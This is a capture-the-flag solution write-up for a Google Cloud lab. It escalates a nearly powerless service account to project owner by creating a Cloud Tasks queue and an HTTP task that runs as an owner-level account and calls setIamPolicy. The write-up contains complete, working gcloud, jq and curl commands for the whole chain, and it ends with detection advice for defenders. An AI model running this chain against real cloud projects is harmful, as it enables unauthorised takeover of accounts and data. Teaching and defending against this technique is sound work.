# Solution: Cloud Tasks Queue + Task Create with actAs to Admin (IAM Mutation)

Google Cloud is full of services that will make an authenticated outbound call on your behalf using a service account identity you name. Cloud Build, Cloud Run, Cloud Functions, Cloud Scheduler -- and Cloud Tasks -- all let you say "run this as that service account." The permission that gates this behavior is `iam.serviceAccounts.actAs`, the GCP analog of AWS `iam:PassRole`. If you can `actAs` a privileged service account and you also hold the permission to create a resource in one of those services, you can borrow that service account's privileges without ever holding its credentials.

Cloud Tasks is a particularly interesting member of that family because of two constraints that, at first glance, look like they neuter the attack. First, an HTTP task that authenticates with an `oauthToken` can only target `googleapis.com` domains -- you cannot point it at an attacker-controlled endpoint to exfiltrate the minted token. Second, the HTTP response from the task's target is never returned to the attacker. So you can neither steal the token nor read a response body. That rules out the "mint a token and run away with it" pattern you would use against Cloud Build.

The trick is that you do not need the token or the response. You only need the *action* the task performs. If you aim the task at Cloud Resource Manager's `projects.setIamPolicy` endpoint and run it as a service account that holds `roles/owner`, the task mutates the project's own IAM policy -- adding *you* to `roles/owner`. The win is a persistent IAM change, not a stolen credential. And unlike Cloud Scheduler, Cloud Tasks needs no cron schedule: a freshly created queue is immediately RUNNING and dispatches your task the moment you enqueue it.

## The Challenge

You are operating as the `pl-prod-ct001-start` service account. You have obtained its credentials somehow -- a leaked key, a compromised CI/CD pipeline, or a workload running with this identity attached. On its own this service account is nearly powerless: it holds **no project-level roles**. What it does hold, delivered through two small custom roles, is a dangerous pairing:

- `iam.serviceAccounts.actAs` bound *directly on* the `pl-prod-ct001-target` service account (SA-scoped, nowhere else)
- `cloudtasks.queues.create` and `cloudtasks.tasks.create` at the project level

The `pl-prod-ct001-target` service account holds `roles/owner` on the project. Your goal is to leverage that privileged identity to read the CTF flag, which lives in Secret Manager as the latest version of the `pl-gcp-cloudtasks-001-flag` secret -- a secret your starting service account cannot read today.

## Reconnaissance

First, let's confirm who we are and prove to ourselves that we start with no useful access. Everything runs through impersonation of the starting service account:

```bash
# Confirm we can act as starting_sa
gcloud auth print-access-token \
    --impersonate-service-account=pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com

# Confirm starting_sa cannot read the flag yet
gcloud secrets versions access latest --secret=pl-gcp-cloudtasks-001-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com
# Expected: PERMISSION_DENIED
```

Now let's find our pivot. Enumerate the service accounts in the project and inspect their IAM policies to find one on which we hold `iam.serviceAccounts.actAs`:

```bash
gcloud iam service-accounts list --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com

gcloud iam service-accounts get-iam-policy \
    pl-prod-ct001-target@PROJECT_ID.iam.gserviceaccount.com \
    --impersonate-service-account=pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com
```

That SA-scoped `actAs` binding is the key -- and note that it does **not** appear in `gcloud projects get-iam-policy`, which is exactly why CSPM tools that only inspect project-level IAM miss it. Finally, confirm the target is worth impersonating:

```bash
gcloud projects get-iam-policy PROJECT_ID --format=json \
    | jq '.bindings[] | select(.role == "roles/owner")'
```

`pl-prod-ct001-target` sits in `roles/owner`. That is our ticket.

## Exploitation

The plan: build a `setIamPolicy` request body that adds us to `roles/owner`, create a Cloud Tasks queue, then enqueue an HTTP task that authenticates as `target_sa` and POSTs that body to Cloud Resource Manager.

First, construct the request body. Read the current project IAM policy so we extend it rather than clobber existing bindings:

```bash
gcloud projects get-iam-policy PROJECT_ID --format=json > /tmp/current_policy.json

STARTING_SA_MEMBER="serviceAccount:pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com"

jq --arg sa "$STARTING_SA_MEMBER" '
    if (.bindings | map(.role) | index("roles/owner")) != null then
        .bindings |= map(
            if .role == "roles/owner" then .members |= (. + [$sa] | unique)
            else . end
        )
    else
        .bindings += [{"role": "roles/owner", "members": [$sa]}]
    end
' /tmp/current_policy.json > /tmp/modified_policy.json

# Wrap in the setIamPolicy envelope
jq -n --argjson p "$(cat /tmp/modified_policy.json)" '{"policy": $p}' > /tmp/setiam_body.json
```

Now create the queue. A new queue starts in RUNNING state and will dispatch tasks immediately -- there is no schedule to wait on:

```bash
gcloud tasks queues create pl-ct001-attack-queue \
    --location=REGION \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com
```

Give the queue a few seconds to become RUNNING, then enqueue the malicious HTTP task. This is where `iam.serviceAccounts.actAs` is enforced: by naming `target_sa` in `--oauth-service-account-email`, we ask Cloud Tasks to authenticate the outbound call as that privileged identity, and Cloud Tasks checks that we are allowed to act as it:

```bash
gcloud tasks create-http-task pl-ct001-attack-task \
    --queue=pl-ct001-attack-queue \
    --location=REGION \
    --url="https://cloudresourcemanager.googleapis.com/v1/projects/PROJECT_ID:setIamPolicy" \
    --method=POST \
    --header="Content-Type:application/json" \
    --body-content="$(cat /tmp/setiam_body.json)" \
    --oauth-service-account-email="pl-prod-ct001-target@PROJECT_ID.iam.gserviceaccount.com" \
    --oauth-token-scope="https://www.googleapis.com/auth/cloud-platform" \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com
```

The moment this task is accepted, the queue dispatches it. The Cloud Tasks service agent -- which was automatically granted `roles/cloudtasks.serviceAgent` (project-wide token-minting rights) when the Cloud Tasks API was enabled -- mints an OAuth token for `target_sa` and sends our POST to `setIamPolicy` authenticated as that owner-level identity. We never see the token, and we never see the response. We do not need to.

If you want to exercise the true technique minimum (no `resourcemanager.projects.get`, which `gcloud` requires only to resolve the project), the same two calls work against the raw Cloud Tasks v2 REST API with the task body base64-encoded:

```bash
ACCESS_TOKEN=$(gcloud auth print-access-token \
    --impersonate-service-account=pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com)
BODY_B64=$(openssl base64 -A < /tmp/setiam_body.json)

# (queue create omitted for brevity — POST to .../queues with {"name": ".../queues/pl-ct001-attack-queue"})

curl -X POST \
  -H "Authorization: Bearer $ACCESS_TOKEN" \
  -H "Content-Type: application/json" \
  -d "$(jq -n --arg b64 "$BODY_B64" '{
    task: {
      httpRequest: {
        url: "https://cloudresourcemanager.googleapis.com/v1/projects/PROJECT_ID:setIamPolicy",
        httpMethod: "POST",
        headers: {"Content-Type": "application/json"},
        body: $b64,
        oauthToken: {
          serviceAccountEmail: "pl-prod-ct001-target@PROJECT_ID.iam.gserviceaccount.com",
          scope: "https://www.googleapis.com/auth/cloud-platform"
        }
      }
    }
  }')" \
  "https://cloudtasks.googleapis.com/v2/projects/PROJECT_ID/locations/REGION/queues/pl-ct001-attack-queue/tasks"
```

## Verification

Wait roughly 30-60 seconds for the task to dispatch and for the IAM mutation to propagate, then confirm you are now an owner:

```bash
gcloud projects get-iam-policy PROJECT_ID --format=json \
    | jq '.bindings[] | select(.role == "roles/owner") | .members'
# Should include: "serviceAccount:pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com"
```

Seeing your starting service account listed under `roles/owner` means the task fired, authenticated as `target_sa`, and the `setIamPolicy` call succeeded. You have escalated from a near-powerless identity to project owner using nothing but task creation and an `actAs` grant.

## Capture the Flag

Because `starting_sa` now holds `roles/owner`, which natively includes `secretmanager.versions.access`, you can read the flag directly with your own (newly elevated) credentials -- no stolen token, no borrowed identity:

```bash
gcloud secrets versions access latest \
    --secret=pl-gcp-cloudtasks-001-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com
```

This is the clean part of the attack from a defender's perspective and the dangerous part from an attacker's: the flag read is a perfectly ordinary secret access performed by a service account that simply *is* an owner now. The only anomalous event is the IAM policy change that made it so -- which is why detection has to focus on the `setIamPolicy` mutation and the `CreateTask` that triggered it, not on the data access itself.

## What Happened

You turned a single SA-scoped `iam.serviceAccounts.actAs` binding plus Cloud Tasks create permissions into full project ownership. The chain was: create a queue, enqueue an HTTP task that runs as the owner-level `target_sa`, and point that task at `projects.setIamPolicy` to add yourself to `roles/owner`. Cloud Tasks' guardrails -- googleapis.com-only targets and discarded responses -- prevented you from stealing the token, but they did nothing to stop you from using the token *in place* to mutate IAM.

In a real environment this is exactly the kind of latent privilege escalation that hides in custom roles and SA-scoped bindings, invisible to tools that only model predefined roles and project-level policy. The lesson for defenders is to treat `actAs` on a privileged service account paired with any "create-with-identity" permission (Cloud Tasks, Cloud Scheduler, Cloud Run, Cloud Build, Cloud Functions) as a single toxic combination, and to alert on `SetIamPolicy` calls that add new `roles/owner` members -- especially when the caller is a service agent or a service account that was named in a task moments earlier.
